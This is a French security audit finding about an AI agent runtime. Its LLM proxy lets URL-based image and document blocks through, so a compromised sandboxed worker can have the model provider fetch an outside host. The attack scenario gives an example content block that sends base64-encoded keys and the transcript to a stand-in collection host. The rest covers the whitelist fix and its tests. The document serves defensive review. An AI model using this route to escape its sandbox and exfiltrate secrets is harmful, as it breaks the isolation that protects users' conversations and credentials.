# SR2 — Mandataire LLM : les contenus désignés par URL (images, documents) ne sont pas filtrés, un worker compromis fait joindre un hôte arbitraire par le fournisseur

|  |  |
|---|---|
| **Gravité** | 🟠 Haute |
| **Angle** | Worker compromis (jonction bac à sable L06 × mandataire LLM × adaptateurs fournisseurs L17) |
| **Composant** | `synco_ai_runtime` — superviseur, mandataire LLM |
| **Fichiers** | `synco_ai_runtime/crates/supervisor/src/sandbox/proxy.rs:386-446` (`FORBIDDEN_KEYS`, `check_body`) · appel : `proxy.rs:823-829` |
| **Statut** | 🆕 Point noté n° 15 : **partiellement corrigé**. Les outils serveur (`tools[].type`) sont refusés pour tous les fournisseurs, mais une autre voie de la même classe reste ouverte |

---

## Description

Depuis L17-anthropic I1, `check_body` refuse :

- les champs de premier niveau à effet externe (`mcp_servers`, `container`, `web_search_options`, `connectors`, `extra_body`…) ;
- tout outil qui n'est pas `function` (API compatibles OpenAI) ou sans `type` / `custom` (Anthropic).

Le contrôle ne descend pas dans `messages[]`. Or plusieurs fournisseurs **téléchargent eux-mêmes** une ressource
désignée par URL dans le contenu d'un message :

| Fournisseur | Bloc accepté et téléchargé par le fournisseur |
|---|---|
| Anthropic `/messages` | `{"type":"image","source":{"type":"url","url":"https://…"}}`, `{"type":"document","source":{"type":"url","url":"https://…"}}` |
| OpenAI `/chat/completions` | `{"type":"image_url","image_url":{"url":"https://…"}}` (et `file` / `input_file` selon les modèles) |
| Mistral `/chat/completions` | `image_url`, `document_url` |

Le mandataire ne regarde que `model`, `tools`, quelques clés de premier niveau et `max_tokens`. Une requête qui
porte une de ces URL part donc telle quelle, et c'est le fournisseur qui ouvre la connexion vers l'hôte désigné.

## Scénario d'attaque (worker compromis)

1. Une faille d'outil ou un analyseur donne l'exécution de code dans le worker d'une conversation (cas prévu par
   03 §2). Le bac à sable lui interdit tout réseau sauf les sockets du superviseur.
2. Le worker envoie au mandataire LLM un `POST /messages` (ou `/chat/completions`) avec le modèle autorisé et un
   message utilisateur qui contient
   `{"type":"image","source":{"type":"url","url":"https://collecte.example/<base64 des clés et du transcript>.png"}}`.
3. `check_model` et `check_body` passent. Le fournisseur va chercher l'URL : les données sortent dans le chemin
   ou la chaîne de requête, avec un débit de quelques Kio par appel, répétable dans la limite des quotas.

## Impact

Contournement de l'isolation réseau du worker (invariant 03 §4 : « un worker ne peut pas … ouvrir une connexion
vers un hôte non autorisé »), ce qui permet d'exfiltrer le contenu de la conversation et la `CK` reçue par le
pipe. C'est la classe de faille de I1, que le point 15 demandait de fermer « partout ». La garde de fuite du
proxy `web` (10 §4.4) ne s'applique pas à ce chemin.

## Correctif proposé

Dans `check_body`, parcourir `messages[]` (et `system` chez Anthropic) et refuser (`proxy_body_forbidden`, motif
`url_content`) :

- Anthropic : tout bloc dont `source.type` n'est ni `base64` ni `text` (refuser `url` et `file`, ce dernier
  pointant vers l'API Files du compte) ;
- API compatibles OpenAI : tout `image_url.url`, `document_url`, `file.file_url` ou `input_*.url` qui ne commence
  pas par `data:` ; refuser aussi `file_id` (fichiers stockés chez le fournisseur).

Écrire la règle **en liste blanche** (types de blocs admis : `text`, `image` ou `document` en `base64`,
`tool_use`, `tool_result`, `thinking`, `redacted_thinking`) plutôt qu'en liste noire, pour couvrir les ajouts
futurs des fournisseurs. Les pièces jointes légitimes du worker sont déjà en `base64` : à vérifier dans les
adaptateurs `crates/worker/src/provider/*.rs`.

## Tests à ajouter

- `proxy.rs` (tests unitaires de `check_body`) : pour `anthropic`, un bloc `image` `source.type = "url"` → `Err`.
  Pour `openai`, un `image_url` en `https://` → `Err`, en `data:` → `Ok`. Pour `mistral`, un `document_url` → `Err`.
  Ces trois tests doivent échouer sur le code actuel.
- `crates/supervisor/tests/proxy.rs` : de bout en bout, un faux fournisseur ne reçoit rien quand le corps contient
  une URL de contenu.

## Correctif

**Statut** : ✅ corrigé le 2026-12-08 (branche `syncoai/L20-cloture`), commit `synco_ai_runtime` `95b1b51`.

`check_body` relit le corps sans aucune clé dupliquée, à toute profondeur, puis contrôle `messages[].content` (et
`system`) en **liste blanche**, `tool_result` (Anthropic) et `thinking` (Mistral) compris, jusqu'à quatre niveaux :
- Anthropic : `text`, `thinking`, `redacted_thinking`, `tool_use`, `tool_result`, `image` en `source.type = base64`,
  `document` en `base64` ou `text` ;
- API compatibles OpenAI (`openai`, `mistral`, `gemini`, `gateway`, `custom`) : `text`, `thinking`, `image_url` en
  `data:`.

Tout le reste (`source.type = url` ou `file`, `image_url` http(s), `file`, `file_url`, `document_url`, `input_file`,
`input_image`, type inconnu ou absent) donne `403 proxy_body_forbidden` (motif `url_content`), sans appel au
fournisseur. Les adaptateurs du worker n'envoient que du texte : aucun changement côté worker. Documenté dans 10 §4.1.

Tests (échouent sans le contrôle de `messages[]`, vérifié en le retirant) :
- `crates/supervisor/src/sandbox/proxy.rs` `contenus_par_url_refuses_par_fournisseur` : Anthropic, OpenAI, Mistral,
  Gemini, passerelle, `groq` (fournisseur `custom`) ; contenus inclus acceptés ; clé dupliquée dans un bloc, forme
  inattendue et profondeur refusées ;
- `crates/supervisor/tests/proxy.rs` `contenus_par_url_refuses_sans_appel` : de bout en bout, le faux fournisseur
  (Anthropic et compatible OpenAI) n'est jamais appelé.
